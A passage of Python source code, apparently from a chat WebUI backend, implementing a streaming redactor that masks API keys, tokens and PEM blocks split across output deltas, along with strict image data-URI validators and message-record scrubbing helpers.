            ignorecase = bool(prefix_re.flags & _re.IGNORECASE)
            needle = text.lower() if ignorecase else text
            max_len, prefixes = _regex_literal_prefix_index(
                getattr(prefix_re, "pattern", ""), ignorecase
            )
            for size in range(min(max_len - 1, len(text)), 0, -1):
                if needle[-size:] not in prefixes:
                    continue
                if self._prefix_starts_at_word_boundary(text, size):
                    return text[-size:]
                break
            return ""
        except Exception:
            # The start scan already failed closed before this helper is
            # reached; if the policy changes again, keep the complete buffer.
            return text

    def _stream_marker_prefix_tail(self, text: str) -> str:
        """Return the trailing part of *text* that could still grow into a marker.

        A marker only matters when the text already contains one in full — the
        redaction pass handles that case. What the tail window has to protect is
        the OTHER case: a marker that has only partially arrived, so its prefix is
        at the very END of the text and the rest arrives with the next delta.

        So the held tail is exactly the longest suffix of *text* that is a
        proper prefix of some marker AND starts where a marker can start — at a
        word boundary. Ordinary text has no such suffix, so nothing is held
        back and the delta is emitted verbatim, which is what keeps a
        non-secret message from being split across two frames.

        Both restrictions are load-bearing for frame atomicity:

        * The suffix must start where a token starts — after whitespace,
          punctuation, or the stream start. ``sk-`` and ``mem0_`` open with
          common letters/prefixes, so holding a mid-word match would split
          most English words (``"dog"`` ending in ``g``, ``"time"`` ending in
          ``me``) at every delta boundary. A marker that reaches the browser
          begins a token, so the boundary rule keeps every real marker while
          leaving prose whole. A marker embedded mid-word is an identifier in
          the one-shot pass too (``_CRED_RE`` is anchored with
          ``(?<![A-Za-z0-9_-])``), so nothing is held for it.
        * The head of the held suffix is remembered after release, so a marker
          whose opening characters crossed a frame edge without being held is
          still caught: the next segment is masked when the joined text is a
          secret and the segment alone is not
          (:meth:`_close_cross_frame_secret`).

        The comparison is CASE-INSENSITIVE: the marker table stores the
        canonical lower-case spelling, while a provider can capitalise the
        same header. A case-sensitive check fails the exact case the tail
        window exists for, so the split header goes out raw and the value
        behind it follows on the next delta with no marker left for
        ``_redact_text`` to key on.

        Env key names are matched separately (:meth:`_stream_env_key_prefix_tail`)
        because their trigger is a regex over the whole keyword, not a literal.

        This is the deliberate trade: a delta ending in a marker prefix at a
        word start is held (and released by the next delta or the flush), so a
        split secret cannot leak its opening characters. Content integrity and
        frame boundaries are preserved for ordinary prose.
        """
        if not text:
            return ""
        lower = text.lower()
        best = ""
        for marker in _STREAM_MARKER_PREFIXES:
            canonical = marker.lower()
            upper = len(canonical) - 1
            boundary_required = canonical not in _STREAM_NO_BOUNDARY_MARKER_PREFIXES
            for size in range(min(upper, len(text)), 0, -1):
                if not canonical.startswith(lower[-size:]):
                    continue
                if (not boundary_required) or self._prefix_starts_at_word_boundary(text, size):
                    if size > len(best):
                        best = text[-size:]
                # A longer suffix already failed the boundary test (or the
                # marker needs none), and every shorter suffix of the same
                # text starts later in the word, so none of them can be a
                # marker opening either.
                break
        env_tail = self._stream_env_key_prefix_tail(text)
        policy_tail = self._stream_policy_prefix_tail(text)
        if len(env_tail) > len(best):
            best = env_tail
        if len(policy_tail) > len(best):
            best = policy_tail
        return best

    def _prefix_starts_at_word_boundary(self, text: str, size: int) -> bool:
        """Whether the last *size* characters of *text* open a token."""
        return self._char_starts_a_token(text, len(text) - size)

    def _char_starts_a_token(self, text: str, start: int) -> bool:
        """Whether position *start* in *text* can begin a token.

        A secret that a provider splits across deltas begins where a token
        begins — after whitespace, punctuation, or the start of the stream. A
        marker-shaped run in the MIDDLE of a word (``"dog"`` ending in ``g``,
        ``"time"`` ending in ``me``) is prose, and holding it would split the
        word across two frames.
        """
        if start > 0:
            previous = text[start - 1]
        else:
            # The run starts at the buffer edge: the previous character, if
            # any, left in an earlier frame.
            previous = self._emitted_tail[-1:] if self._emitted_tail else ""
        if not previous:
            return True
        return not (previous.isalnum() or previous == "_")

    def _mask_runs_to_buffer_end(self, buf: str, start: int) -> bool:
        """True when the secret opening at *start* continues to the buffer end.

        The window-expiry check must tell a false-positive start (no secret
        ever forms there — an ordinary "Bearer" with no token, a bare key
        name) from a real secret that is simply LONGER than the window.
        ``_redact_text`` masks whole shapes, so masking the text from *start*
        answers it directly: a secret still running leaves the masked text
        ending exactly where the buffer ends (the pattern matched greedily
        through the last character), while a completed secret leaves
        ordinary text after the mask inside the same buffer.
        """
        segment = buf[start:]
        try:
            masked = _redact_text(segment, _enabled=True)
        except Exception:
            # Safety cannot be established at the window edge; keep the pin.
            return True
        if masked == segment:
            # An unterminated PEM block (BEGIN arrived, END has not) is KEPT
            # unchanged by the fallback redactor, so masked==segment here does
            # NOT prove the start never became a secret — the marker-free body
            # is still live and its END may arrive with a later delta. Releasing
            # it streams the whole block past the PEM window in the clear.
            if "-----begin" in segment.lower() and "-----end" not in segment.lower():
                return True
            return False  # nothing masked here: the start never became a secret
        # The fallback mask KEEPS the last four characters visible, so "the
        # masked text still ends in the segment's own tail" is exactly what a
        # growing secret looks like — not proof that it finished. Trusting the
        # tail comparison alone calls a long JWT complete at the window edge
        # and strands its tail in the buffer, header-less, for every later
        # release. A completed secret always leaves ordinary text after its
        # mask, so the mask product no longer touches the end.
        if _MASK_PRODUCT_AT_END_RE.search(masked):
            return True
        shared = 0
        limit = min(len(masked), len(segment))
        while (
            shared < limit
            and masked[len(masked) - 1 - shared] == segment[len(segment) - 1 - shared]
        ):
            shared += 1
        return shared == 0

    def feed(self, delta: str) -> str:
        """Consume one delta; return the redacted text safe to emit now.

        The return value may be shorter than *delta* (or empty): anything
        that could still grow into a secret with the next delta is held in
        the tail window and released by a later feed() or by flush().
        """
        if not self._enabled:
            return delta
        if not isinstance(delta, str) or not delta:
            return ""
        buf = self._tail + delta
        starts, pem, policy_complete = _stream_secret_starts(buf)
        if not policy_complete:
            # Runtime plugin prefixes are unknown. Hold rather than release a
            # split secret; a later healthy feed scans this whole buffer again.
            self._tail = buf
            return ""
        # A marker already present in the buffer is redacted in full, so the
        # buffer can be cut right before it. A marker that has only partially
        # arrived lives at the very end and is held by the prefix tail below.
        cut = len(buf)
        for start in sorted(starts):
            if start >= cut:
                continue
            window = (
                _STREAM_DELTA_PEM_WINDOW if start in pem else _STREAM_DELTA_WINDOW
            )
            # Window expiry releases a start that never became a secret — an
            # ordinary "Bearer" with no token, a bare key name. It must NOT
            # release one that did: _redact_text masks whole shapes, so a
            # secret longer than the window (a long JWT, a multi-kilobyte
            # PEM block) is masked only up to the cut, and the remaining
            # value would leave the buffer without the header its pattern
            # anchors on — escaping every later release, live and replayed.
            # A secret whose mask still runs to the buffer end therefore
            # keeps its pin past the window.
            if start + window <= cut and not self._mask_runs_to_buffer_end(buf, start):
                continue
            cut = start
            break
        # Hold back only the trailing run that could still become a marker.
        # Retaining a prefix may only REDUCE the cut: the loop above may have
        # pinned it at a secret start, and a marker-shaped suffix of the whole
        # buffer ("SG" ahead of "SG.") must not drag the cut forward past that
        # pin — that would release the secret's opening characters unmasked
        # while the prefix check only ever saw the prefix.
        held = self._stream_marker_prefix_tail(buf)
        if held:
            cut = min(cut, len(buf) - len(held))
        if cut <= 0:
            self._tail = buf
            return ""
        raw_emitted = buf[:cut]
        try:
            emitted = _redact_text(raw_emitted, _enabled=True)
        except Exception:
            # The policy changed after the start scan. Keep the complete buffer
            # for the next healthy feed instead of surfacing a mid-stream error.
            self._tail = buf
            return ""
        emitted = self._close_cross_frame_secret(raw_emitted, emitted)
        self._tail = buf[cut:]
        self._remember_emitted(emitted)
        return emitted

    def _close_cross_frame_secret(self, raw: str, masked: str) -> str:
        """Mask a secret whose head already left in an earlier frame.

        The tail window holds a marker prefix at a token start, so a split
        secret is normally held until its marker completes. Two cases slip
        past it: the marker's opening characters sat mid-word (not held, by
        the boundary rule), or the segment reaches the window edge. Neither
        piece is a secret on its own, so ``_redact_text`` leaves both verbatim
        and the browser would reassemble the whole key.

        Re-scan the remembered emitted head together with this segment. When
        the joined text is maskable where the segment alone is not, the frame
        edge cut a secret in two and this segment is its body: emit no partial
        of it.
        """
        if not raw or not masked or not self._emitted_tail:
            return masked
        if masked != raw:
            # This segment already carried a mask of its own; nothing to add.
            return masked
        joined = self._emitted_tail + raw
        try:
            masked_joined = _redact_text(joined, _enabled=True)
        except Exception:
            # Safety cannot be established across the frame edge: fail closed.
            return _STREAM_SPLIT_SECRET_TEXT
        if masked_joined == joined:
            return masked
        return _STREAM_SPLIT_SECRET_TEXT

    def _remember_emitted(self, emitted: str) -> None:
        """Keep the last few emitted characters for the cross-frame check."""
        if not emitted or not self._enabled:
            return
        self._emitted_tail = (self._emitted_tail + emitted)[-_STREAM_EMITTED_TAIL_LEN:]

    def flush(self) -> str:
        """Release the held tail when the stream settles (done/apperror/end)."""
        tail, self._tail = self._tail, ""
        if not self._enabled or not tail:
            return tail
        released = _redact_stream_tail(tail)
        # The released tail can still be the body of a secret whose head left
        # in an earlier frame; the same cross-frame check applies here.
        released = self._close_cross_frame_secret(tail, released)
        self._remember_emitted(released)
        return released

    def has_pending_tail(self) -> bool:
        """True while feed() is holding text back for the next delta.

        #9226 review: a frame emitted while text is still held is not a
        complete redaction state — a WebUI restart would lose the held text and
        its tail window, so such a frame must not stamp a replay cursor.
        """
        return bool(self._tail)

    def snapshot_tail(self) -> str:
        """Return the redacted held tail without releasing it.

        Cancellation snapshots need text the provider has already delivered even
        while the live stream must keep holding it for cross-delta masking. This
        projection is deliberately separate from ``flush()``: reading it must not
        open the tail window or permit a late reasoning event after Stop.
        """
        if not self._enabled or not self._tail:
            return self._tail
        return _redact_stream_tail(self._tail)


def flush_stream_delta_tail(delta_redactor, put) -> bool:
    """Release the redactor's held tail as a token frame before a boundary.

    The tail window holds text that belongs to the paragraph that produced it.
    A paragraph boundary (``interim_assistant``) and every terminal event
    (``done`` / ``stream_end`` / ``apperror``, plus the gateway's failed runs)
    must release it BEFORE the boundary frame — otherwise the held character
    run is appended to the next paragraph, and a replay reconstructs it there.

    Returns True when a token frame was emitted.
    """
    held = delta_redactor.flush()
    if not held:
        return False
    put('token', {'text': held})
    return True


def _reasoning_snapshot_registries():
    """Return the live (lock, mirror, held projection) for reasoning snapshots.

    Resolved through ``api.config`` on every call, mirroring ``cancel_stream``:
    a registry rebound at runtime must be the one both writers and the Stop
    snapshot see.
    """
    from api import config as _live_config

    return (
        _live_config.STREAMS_LOCK,
        _live_config.STREAM_REASONING_TEXT,
        _live_config.STREAM_REASONING_CANCEL_TAIL,
    )


def feed_stream_reasoning(stream_id: str, redactor, delta: str) -> str:
    """Feed one reasoning delta and refresh Stop's snapshot inputs atomically.

    #9226 (Greptile round-4): ``cancel_stream()`` reads the released reasoning
    mirror (STREAM_REASONING_TEXT) plus the held-tail projection
    (STREAM_REASONING_CANCEL_TAIL) under STREAMS_LOCK. The redactor advance,
    the projection refresh and the mirror append must all happen inside that
    SAME critical section: a Stop landing between two of them observes a pair
    that belongs to different moments (old mirror + new tail drops the text
    just released; new mirror + old tail duplicates it) and persists truncated
    reasoning. Returns the redacted text safe to publish now.

    The projection is only refreshed when the stream already owns a row in it
    (registered streams initialize it), so a direct relay caller with no
    registered stream never creates a permanent global entry.
    """
    lock, mirror, projection = _reasoning_snapshot_registries()
    with lock:
        safe = redactor.feed(delta)
        if stream_id in projection:
            projection[stream_id] = redactor.snapshot_tail()
        if safe and stream_id in mirror:
            mirror[stream_id] += safe
        return safe


def release_stream_reasoning_tail(stream_id: str, redactor) -> str:
    """Release the held reasoning tail and update Stop's snapshot atomically.

    #9226: ``flush()`` empties the redactor tail, so clearing the projection
    and appending the released text to the mirror must share ONE STREAMS_LOCK
    critical section with it — Stop's snapshot reads both under that lock. A
    Stop in between would see the tail already cleared from the projection
    while the released characters had not reached the mirror yet.

    The returned text is already redacted and must not be fed through the
    redactor again.
    """
    lock, mirror, projection = _reasoning_snapshot_registries()
    with lock:
        held = redactor.flush()
        if stream_id in projection:
            projection[stream_id] = ""
        if held and stream_id in mirror:
            mirror[stream_id] += held
        return held


def redact_stream_boundary_text(text: str, *, enabled: bool | None = None) -> str:
    """Redact a whole segment before it is re-sent as a boundary frame.

    ``interim_assistant`` carries the segment text again (the browser uses it
    as a completed prose boundary), so it must obey the same redaction
    contract as the token deltas that streamed that segment — including the
    ``api_redact_enabled`` opt-out: with redaction off, the deltas and the
    saved-session projection carry the segment verbatim, and masking the
    boundary frame alone would make the live view diverge from both.
    *enabled* defaults to the configured setting; the streaming bridge
    passes the owning redactor's snapshot so the two agree even if the
    setting changes mid-run.
    """
    if not text:
        return text
    return _redact_text(text, _enabled=enabled)


_RASTER_IMAGE_DATA_URI_PREFIXES = (
    ("data:image/png;base64,", "png"),
    ("data:image/jpeg;base64,", "jpeg"),
    ("data:image/jpg;base64,", "jpeg"),
    ("data:image/gif;base64,", "gif"),
    ("data:image/webp;base64,", "webp"),
    ("data:image/bmp;base64,", "bmp"),
)


def _is_native_raster_data_uri(text: str) -> bool:
    """Return whether *text* is one complete, canonical raster data URI.

    Native image content is opaque binary, not text that the credential regexes
    can safely rewrite. The exemption is a credential-boundary decision, so a
    matching header or magic prefix is not enough: decode the entire canonical
    base64 payload and require the image format to terminate exactly at the end
    of the decoded bytes. Any malformed, ambiguous, or trailing content falls
    through to normal text redaction.
    """
    if not isinstance(text, str):
        return False
    image_kind = None
    payload_start = 0
    for prefix, candidate_kind in _RASTER_IMAGE_DATA_URI_PREFIXES:
        # URI schemes and MIME type tokens are case-insensitive. Only normalize
        # this short header slice — never the multi-megabyte base64 payload.
        if text[:len(prefix)].lower() == prefix:
            image_kind = candidate_kind
            payload_start = len(prefix)
            break
    if image_kind is None:
        return False

    payload = text[payload_start:]
    if not payload:
        return False
    try:
        raw = _base64.b64decode(payload, validate=True)
    except (_binascii.Error, ValueError):
        return False
    # validate=True rejects foreign characters and misplaced padding; this
    # round-trip also rejects non-canonical pad bits and missing/extra padding.
    if _base64.b64encode(raw).decode("ascii") != payload:
        return False

    if image_kind == "png":
        return _is_complete_png(raw)
    if image_kind == "jpeg":
        return _is_complete_jpeg(raw)
    if image_kind == "gif":
        return _is_complete_gif(raw)
    if image_kind == "webp":
        return _is_complete_webp(raw)
    if image_kind == "bmp":
        return _is_complete_bmp(raw)
    return False


def _is_complete_png(raw: bytes) -> bool:
    if not raw.startswith(b"\x89PNG\r\n\x1a\n"):
        return False
    pos = 8
    chunk_index = 0
    saw_idat = False
    while pos < len(raw):
        if pos + 12 > len(raw):
            return False
        length = int.from_bytes(raw[pos:pos + 4], "big")
        chunk_type = raw[pos + 4:pos + 8]
        data_start = pos + 8
        data_end = data_start + length
        chunk_end = data_end + 4
        if chunk_end > len(raw):
            return False
        if not all((65 <= value <= 90) or (97 <= value <= 122) for value in chunk_type):
            return False
        if not 65 <= chunk_type[2] <= 90:  # PNG reserved bit must be zero.
            return False
        expected_crc = int.from_bytes(raw[data_end:chunk_end], "big")
        actual_crc = _binascii.crc32(chunk_type + raw[data_start:data_end]) & 0xFFFFFFFF
        if actual_crc != expected_crc:
            return False

        if chunk_index == 0:
            if chunk_type != b"IHDR" or length != 13:
                return False
            width = int.from_bytes(raw[data_start:data_start + 4], "big")
            height = int.from_bytes(raw[data_start + 4:data_start + 8], "big")
            bit_depth = raw[data_start + 8]
            color_type = raw[data_start + 9]
            valid_depths = {
                0: {1, 2, 4, 8, 16},
                2: {8, 16},
                3: {1, 2, 4, 8},
                4: {8, 16},
                6: {8, 16},
            }
            if (
                not width
                or not height
                or bit_depth not in valid_depths.get(color_type, set())
                or raw[data_start + 10] != 0
                or raw[data_start + 11] != 0
                or raw[data_start + 12] not in {0, 1}
            ):
                return False
        elif chunk_type == b"IHDR":
            return False

        if chunk_type == b"IDAT":
            saw_idat = True
        if chunk_type == b"IEND":
            return length == 0 and saw_idat and chunk_end == len(raw)
        pos = chunk_end
        chunk_index += 1
    return False


_JPEG_SOF_MARKERS = {
    0xC0, 0xC1, 0xC2, 0xC3,
    0xC5, 0xC6, 0xC7,
    0xC9, 0xCA, 0xCB,
    0xCD, 0xCE, 0xCF,
}


def _mpf_image_ranges(data: bytes, base: int) -> list[tuple[int, int]] | None:
    """Read an MP Index TIFF inside APP2; offsets are relative to its header.

    Only the declared JPEG extents are trusted, not a decoder's willingness to
    ignore trailing bytes. The caller checks contiguous coverage and each JPEG.
    """
    if len(data) < 8 or data[:4] not in {b"II\x2a\x00", b"MM\x00\x2a"}:
        return None
    order = "little" if data[:2] == b"II" else "big"

    def uint(pos: int, size: int = 4) -> int:
        return int.from_bytes(data[pos:pos + size], order)

    ifd = uint(4)
    if ifd < 8 or ifd + 2 > len(data):
        return None
    count = uint(ifd, 2)
    table_end = ifd + 2 + 12 * count
    if table_end + 4 > len(data):
        return None
    tags = {}
    for pos in range(ifd + 2, table_end, 12):
        tag = uint(pos, 2)
        if tag in tags:
            return None
        tags[tag] = (uint(pos + 2, 2), uint(pos + 4), uint(pos + 8))
    if tags.get(0xB001, ())[:2] != (4, 1):
        return None
    images = tags[0xB001][2]
    entry = tags.get(0xB002)
    if not entry or images < 2 or entry[:2] != (7, 16 * images):
        return None
    offset = entry[2]
    if offset < table_end + 4 or offset + 16 * images > len(data):
        return None
    ranges = []
    for index in range(images):
        pos = offset + index * 16
        attributes, size, relative = uint(pos), uint(pos + 4), uint(pos + 8)
        if attributes & 0x07000000 or size < 4 or (index == 0 and relative != 0):
            return None
        start = 0 if index == 0 else base + relative
        ranges.append((start, start + size))
    return ranges


_SEF_MAX_ENTRIES = 64
_SEF_BLOCK_NAME = _re.compile(rb"[\x21-\x7e]+")


def _is_samsung_sef_trailer(data: bytes) -> bool:
    """Return whether *data* is exactly one Samsung SEF trailer.

    Samsung cameras append a Samsung Extended Format trailer after the JPEG EOI:
    data blocks, then an ``SEFH`` directory, then ``<directory length> SEFT``.
    Each directory entry is ``u16 0, u16 type, u32 offset back from SEFH,
    u32 size``, and each block starts with ``u16 0, u16 type, u32 name length,
    name``. Like MPF, the bytes must be fully accounted for: the blocks tile the
    whole region from EOI up to SEFH with no gaps or overlaps, every header
    matches its entry, and nothing follows SEFT.

    The tiling is proven from the directory alone before any block is read, so
    each block byte is looked at most once: overlapping entries that all point
    at one huge block are rejected without scanning it (projections run this on
    every GET).
    """
    if len(data) < 20 or data[-4:] != b"SEFT":
        return False
    dir_len = int.from_bytes(data[-8:-4], "little")
    dir_pos = len(data) - 8 - dir_len
    if dir_pos <= 0 or data[dir_pos:dir_pos + 4] != b"SEFH":
        return False
    count = int.from_bytes(data[dir_pos + 8:dir_pos + 12], "little")
    if not 1 <= count <= _SEF_MAX_ENTRIES or dir_len != 12 + 12 * count:
        return False
    blocks = []
    for index in range(count):
        entry = dir_pos + 12 + 12 * index
        if data[entry:entry + 2] != b"\0\0":
            return False
        offset = int.from_bytes(data[entry + 4:entry + 8], "little")
        size = int.from_bytes(data[entry + 8:entry + 12], "little")
        start = dir_pos - offset
        if offset > dir_pos or size < 8 or start + size > dir_pos:
            return False
        blocks.append((start, size, data[entry + 2:entry + 4]))
    end = 0
    for start, size, _kind in sorted(blocks):
        if start != end:
            return False
        end = start + size
    if end != dir_pos:
        return False
    for start, size, kind in blocks:
        if data[start:start + 2] != b"\0\0" or data[start + 2:start + 4] != kind:
            return False
        name_len = int.from_bytes(data[start + 4:start + 8], "little")
        if name_len < 1 or 8 + name_len > size:
            return False
        if _SEF_BLOCK_NAME.fullmatch(data, start + 8, start + 8 + name_len) is None:
            return False
    return True


def _is_complete_jpeg(raw: bytes, *, _allow_mpf: bool = True) -> bool:
    if len(raw) < 4 or raw[:2] != b"\xff\xd8":
        return False
    pos = 2
    saw_sof = False
    saw_scan = False
    mpf_ranges = None
    while pos < len(raw):
        marker_start = pos
        if raw[pos] != 0xFF:
            return False
        while pos < len(raw) and raw[pos] == 0xFF:
            pos += 1
        if pos >= len(raw):
            return False
        marker = raw[pos]
        pos += 1
        if marker == 0xD9:
            if not saw_sof or not saw_scan:
                return False
            if mpf_ranges is None:
                return pos == len(raw) or (_allow_mpf and _is_samsung_sef_trailer(raw[pos:]))
            if mpf_ranges[0] != (0, pos):
                return False
            # No gaps, overlaps, undeclared pictures or post-EOI payloads.
            for start, end in mpf_ranges[1:]:
                if start != pos or end > len(raw):
                    return False
                if not _is_complete_jpeg(raw[start:end], _allow_mpf=False):
                    return False
                pos = end
            return pos == len(raw) or _is_samsung_sef_trailer(raw[pos:])
        if marker in {0x00, 0x01, 0xD8} or 0xD0 <= marker <= 0xD7:
            return False
        if pos + 2 > len(raw):
            return False
        segment_length = int.from_bytes(raw[pos:pos + 2], "big")
        if segment_length < 2:
            return False
        segment_end = pos + segment_length
        if segment_end > len(raw):
            return False
        if _allow_mpf and marker == 0xE2 and raw[pos + 2:pos + 6] == b"MPF\x00":
            if mpf_ranges is not None:
                return False
            mpf_ranges = _mpf_image_ranges(raw[pos + 6:segment_end], pos + 6)
            if mpf_ranges is None:
                return False
        if marker in _JPEG_SOF_MARKERS:
            if segment_length < 8:
                return False
            saw_sof = True
        if marker != 0xDA:
            pos = segment_end
            continue

        saw_scan = True
        pos = segment_end
        while pos < len(raw):
            if raw[pos] != 0xFF:
                pos += 1
                continue
            marker_start = pos
            while pos < len(raw) and raw[pos] == 0xFF:
                pos += 1
            if pos >= len(raw):
                return False
            scan_marker = raw[pos]
            if scan_marker == 0x00 or 0xD0 <= scan_marker <= 0xD7:
                pos += 1
                continue
            pos = marker_start
            break
        else:
            return False
    return False


def _gif_subblocks_end(raw: bytes, pos: int) -> int | None:
    while pos < len(raw):
        size = raw[pos]
        pos += 1
        if size == 0:
            return pos
        if pos + size > len(raw):
            return None
        pos += size
    return None


def _is_complete_gif(raw: bytes) -> bool:
    if len(raw) < 14 or not raw.startswith((b"GIF87a", b"GIF89a")):
        return False
    width = int.from_bytes(raw[6:8], "little")
    height = int.from_bytes(raw[8:10], "little")
    if not width or not height:
        return False
    packed = raw[10]
    pos = 13
    if packed & 0x80:
        pos += 3 * (1 << ((packed & 0x07) + 1))
    if pos > len(raw):
        return False
    saw_image = False
    while pos < len(raw):
        introducer = raw[pos]
        pos += 1
        if introducer == 0x3B:
            return saw_image and pos == len(raw)
        if introducer == 0x21:
            if pos >= len(raw):
                return False
            pos += 1  # extension label
            end = _gif_subblocks_end(raw, pos)
            if end is None:
                return False
            pos = end
            continue
        if introducer != 0x2C or pos + 9 > len(raw):
            return False
        image_width = int.from_bytes(raw[pos + 4:pos + 6], "little")
        image_height = int.from_bytes(raw[pos + 6:pos + 8], "little")
        image_packed = raw[pos + 8]
        if not image_width or not image_height:
            return False
        pos += 9
        if image_packed & 0x80:
            pos += 3 * (1 << ((image_packed & 0x07) + 1))
        if pos >= len(raw):
            return False
        lzw_minimum_code_size = raw[pos]
        if not 2 <= lzw_minimum_code_size <= 11:
            return False
        pos += 1
        end = _gif_subblocks_end(raw, pos)
        if end is None:
            return False
        pos = end
        saw_image = True
    return False


def _is_webp_image_chunk(chunk_type: bytes, data: bytes) -> bool:
    if chunk_type == b"VP8 ":
        if len(data) < 10 or data[3:6] != b"\x9d\x01\x2a":
            return False
        width = int.from_bytes(data[6:8], "little") & 0x3FFF
        height = int.from_bytes(data[8:10], "little") & 0x3FFF
        return bool(width and height)
    if chunk_type == b"VP8L":
        # The three high bits of the fifth byte are the version number. The
        # current lossless bitstream defines only version zero.
        return len(data) >= 5 and data[0] == 0x2F and not data[4] & 0xE0
    return False


def _is_complete_webp_frame(data: bytes) -> bool:
    """Validate the nested chunks in one extended-WebP animation frame."""
    if len(data) < 16 or data[15] & 0xFC:
        return False
    pos = 16
    saw_image = False
    while pos < len(data):
        if pos + 8 > len(data):
            return False
        chunk_type = data[pos:pos + 4]
        chunk_size = int.from_bytes(data[pos + 4:pos + 8], "little")
        data_start = pos + 8
        data_end = data_start + chunk_size
        chunk_end = data_end + (chunk_size & 1)
        if chunk_end > len(data):
            return False
        chunk_data = data[data_start:data_end]
        if chunk_type in {b"VP8 ", b"VP8L"}:
            if saw_image or not _is_webp_image_chunk(chunk_type, chunk_data):
                return False
            saw_image = True
        elif chunk_type != b"ALPH":
            return False
        pos = chunk_end
    return saw_image and pos == len(data)


def _is_complete_webp(raw: bytes) -> bool:
    if (
        len(raw) < 20
        or raw[:4] != b"RIFF"
        or raw[8:12] != b"WEBP"
        or int.from_bytes(raw[4:8], "little") + 8 != len(raw)
    ):
        return False
    pos = 12
    saw_image = False
    while pos < len(raw):
        if pos + 8 > len(raw):
            return False
        chunk_type = raw[pos:pos + 4]
        chunk_size = int.from_bytes(raw[pos + 4:pos + 8], "little")
        data_start = pos + 8
        data_end = data_start + chunk_size
        chunk_end = data_end + (chunk_size & 1)
        if chunk_end > len(raw):
            return False
        data = raw[data_start:data_end]
        if chunk_type in {b"VP8 ", b"VP8L"}:
            if saw_image or not _is_webp_image_chunk(chunk_type, data):
                return False
            saw_image = True
        elif chunk_type == b"VP8X":
            if len(data) != 10 or data[0] & 0x81 or any(data[1:4]):
                return False
        elif chunk_type == b"ANMF":
            if not _is_complete_webp_frame(data):
                return False
            saw_image = True
        pos = chunk_end
    return saw_image and pos == len(raw)


def _is_complete_bmp(raw: bytes) -> bool:
    if len(raw) < 26 or raw[:2] != b"BM":
        return False
    if int.from_bytes(raw[2:6], "little") != len(raw):
        return False
    pixel_offset = int.from_bytes(raw[10:14], "little")
    dib_size = int.from_bytes(raw[14:18], "little")
    if dib_size == 12:
        width = int.from_bytes(raw[18:20], "little")
        height = int.from_bytes(raw[20:22], "little")
        planes = int.from_bytes(raw[22:24], "little")
        bits_per_pixel = int.from_bytes(raw[24:26], "little")
    elif dib_size >= 40 and 14 + dib_size <= len(raw):
        width = int.from_bytes(raw[18:22], "little", signed=True)
        height = int.from_bytes(raw[22:26], "little", signed=True)
        planes = int.from_bytes(raw[26:28], "little")
        bits_per_pixel = int.from_bytes(raw[28:30], "little")
    else:
        return False
    return (
        bool(width)
        and bool(height)
        and planes == 1
        and bits_per_pixel in {1, 2, 4, 8, 16, 24, 32}
        and 14 + dib_size <= pixel_offset < len(raw)
    )


def _redact_value(v, *, _enabled: bool | None = None):
    """Recursively redact credentials from strings, dicts, and lists.

    ``_enabled`` is threaded through so a single response-level redact pass
    only reads settings.json once. (Opus pre-release perf fix.)

    Containers are rebuilt only when a descendant actually changed. The
    overwhelming majority of a transcript carries no credential marker, so the
    previous unconditional dict/list comprehension deep-copied the entire
    payload — tens of MB per response — to reproduce an identical structure.
    That copy is pure CPU under the GIL (allocation and refcounting never
    release it), which serialized concurrent tab loads on a threaded server.

    Returning the original object when nothing changed is safe because callers
    treat redacted output as read-only: ``_public_message_projection`` builds a
    fresh ``item`` dict per message, and ``redact_session_data`` builds a fresh
    ``result``. Nothing mutates a value returned from here in place, so sharing
    an unmodified subtree cannot leak a later mutation back into session state.
    The redacting path is unchanged: as soon as one string is masked, every
    container on the path to it is rebuilt and the caller's original is left
    untouched.
    """
    if isinstance(v, str):
        return _redact_text(v, _enabled=_enabled)
    if isinstance(v, dict):
        out = None
        for key, value in v.items():
            redacted = _redact_value(value, _enabled=_enabled)
            if redacted is value:
                continue
            if out is None:
                out = dict(v)
            out[key] = redacted
        return v if out is None else out
    if isinstance(v, list):
        out = None
        for index, item in enumerate(v):
            redacted = _redact_value(item, _enabled=_enabled)
            if redacted is item:
                continue
            if out is None:
                out = list(v)
            out[index] = redacted
        return v if out is None else out
    return v


def _redact_message_content_part(part, *, _enabled: bool):
    """Redact one canonical ``messages[*].content[*]`` part.

    The raster exemption exists only at this authoritative schema position.
    Image-shaped dictionaries in metadata, tools, todos, journals, or arbitrary
    nested values remain on the normal fail-closed redaction path.
    """
    if not _enabled or not (
        isinstance(part, dict)
        and part.get("type") == "image_url"
        and isinstance(part.get("image_url"), dict)
    ):
        return _redact_value(part, _enabled=_enabled)
    result = {}
    for key, value in part.items():
        if key != "image_url":
            result[key] = _redact_value(value, _enabled=_enabled)
            continue
        result[key] = {
            image_key: image_value
            if image_key == "url" and _is_native_raster_data_uri(image_value)
            else _redact_value(image_value, _enabled=_enabled)
            for image_key, image_value in value.items()
        }
    return result


def _scrub_alias_record(record):
    """Copy one schema record while removing private replay aliases.

    This deliberately copies only one record level.  Values such as a tool's
    ``args`` or a function's opaque ``arguments`` are business payloads, not
    nested WebUI records, so parsing or recursively walking them would corrupt
    valid user data.
    """
    if not isinstance(record, dict):
        return _copy_json_value(record)
    return {
        key: _copy_json_value(value)
        for key, value in record.items()
        if key not in _PUBLIC_MESSAGE_INTERNAL_FIELDS
    }


def _scrub_content_part(part):
    """Scrub one canonical ``messages[*].content[*]`` part."""
    return _scrub_alias_record(part)


def _scrub_function_record(function):
    """Scrub a tool-call function envelope without parsing arguments."""
    return _scrub_alias_record(function)


def _scrub_tool_call_record(tool_call):
    """Scrub one canonical tool-call record and its function envelope."""
    result = _scrub_alias_record(tool_call)
    if not isinstance(tool_call, dict):
        return result
    function = tool_call.get("function")
    if isinstance(function, dict):
        result["function"] = _scrub_function_record(function)
    return result


def _scrub_message_record(message, *, preserve_api_content: bool = False):
    """Scrub one message record along its authoritative nested schema paths."""
    if not isinstance(message, dict):
        return _copy_json_value(message)
    result = _scrub_alias_record(message)
    if preserve_api_content and isinstance(message.get("api_content"), str) and message.get("api_content"):
        result["api_content"] = message["api_content"]
    content = message.get("content")
    if isinstance(content, list):
        result["content"] = [_scrub_content_part(part) for part in content]
    tool_calls = message.get("tool_calls")
    if isinstance(tool_calls, list):
        result["tool_calls"] = [_scrub_tool_call_record(call) for call in tool_calls]
    return result


def _scrub_message_records(messages, *, preserve_api_content: bool = False):
    if not isinstance(messages, list):
        return _copy_json_value(messages)
    return [
        _scrub_message_record(message, preserve_api_content=preserve_api_content)
        for message in messages
    ]


def _scrub_tool_call_records(tool_calls):
    if not isinstance(tool_calls, list):
        return _copy_json_value(tool_calls)
    return [_scrub_tool_call_record(call) for call in tool_calls]


def _scrub_runtime_journal_snapshot(snapshot):
